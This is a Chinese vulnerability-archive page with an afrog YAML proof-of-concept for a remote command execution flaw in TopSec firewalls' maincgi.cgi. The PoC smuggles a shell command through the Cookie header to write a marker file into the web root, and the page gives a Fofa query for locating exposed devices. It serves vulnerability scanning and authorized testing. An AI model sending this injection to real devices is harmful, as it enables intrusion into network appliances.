---
title: 'topsec-maincgi-cookie-rce: 天融信防火墙 Cookie 参数命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 天融信
product: topsec-maincgi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-maincgi-cookie-rce.yaml
biupoc_url: https://poc.biu.life/ti/8-WhNSiH2XFiZXVvVfnkKn3NAf-Bze5B8dKk-lpx7Kj0-2W3AjCOh0H6mA1nO_kzfmNQyRW-XsYUZr1IYMW-EmbLfu2A8s7PYircjiEI0lZpUG5Md2KhlwtARGqhtkK89R5G2cCz
references:
- https://blog.csdn.net/m0_71285176/article/details/135504899
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_maincgi.cgi%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2016-06430
- https://cn-sec.com/archives/2374069.html
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdpm0
- https://cn-sec.com/archives/2355927.html
- https://blog.csdn.net/qq_36618918/article/details/135381211
- https://blog.csdn.net/jjjj1029056414/article/details/135375807
- https://blog.csdn.net/wintercc1219/article/details/136028029
- https://qkl.seebug.org/vuldb/ssvid-92333
- https://github.com/emadshanab/goby-poc/blob/main/TOPSEC-Firewall-maincgi-cgi-RCE.json
- https://blog.csdn.net/m0_61869253/article/details/137548690
---

# topsec-maincgi-cookie-rce: 天融信防火墙 Cookie 参数命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8-WhNSiH2XFiZXVvVfnkKn3NAf-Bze5B8dKk-lpx7Kj0-2W3AjCOh0H6mA1nO_kzfmNQyRW-XsYUZr1IYMW-EmbLfu2A8s7PYircjiEI0lZpUG5Md2KhlwtARGqhtkK89R5G2cCz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：topsec-maincgi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: title="Web User Login" && body="/cgi/maincgi.cgi?Url=VerifyCode"

## PoC

```yaml
id: topsec-maincgi-cookie-rce

info:
  name: 天融信防火墙 Cookie 参数命令执行漏洞
  author: Str1am
  severity: critical
  verified: true
  description: |-
    Fofa: title="Web User Login" && body="/cgi/maincgi.cgi?Url=VerifyCode"
  tags: topsec,rce
  created: 2023/12/08

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: GET
      path: /cgi/maincgi.cgi?Url=aa
      headers:
        Cookie: session_id_443=1|echo 'nvgjngfszfzahgf1' > /www/htdocs/site/image/{{randstr}}.txt;
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /site/image/{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(b'nvgjngfszfzahgf1')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_topsec-maincgi-cookie-rce-天融信防火墙-cookie-参数命令执行漏洞.yaml`](../../pocs/2025/2025_topsec-maincgi-cookie-rce-天融信防火墙-cookie-参数命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-maincgi-cookie-rce.yaml
- https://blog.csdn.net/m0_71285176/article/details/135504899
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_maincgi.cgi%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2016-06430
- https://cn-sec.com/archives/2374069.html
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdpm0
- https://cn-sec.com/archives/2355927.html
- https://blog.csdn.net/qq_36618918/article/details/135381211
- https://blog.csdn.net/jjjj1029056414/article/details/135375807
- https://blog.csdn.net/wintercc1219/article/details/136028029
- https://qkl.seebug.org/vuldb/ssvid-92333
- https://github.com/emadshanab/goby-poc/blob/main/TOPSEC-Firewall-maincgi-cgi-RCE.json
- https://blog.csdn.net/m0_61869253/article/details/137548690
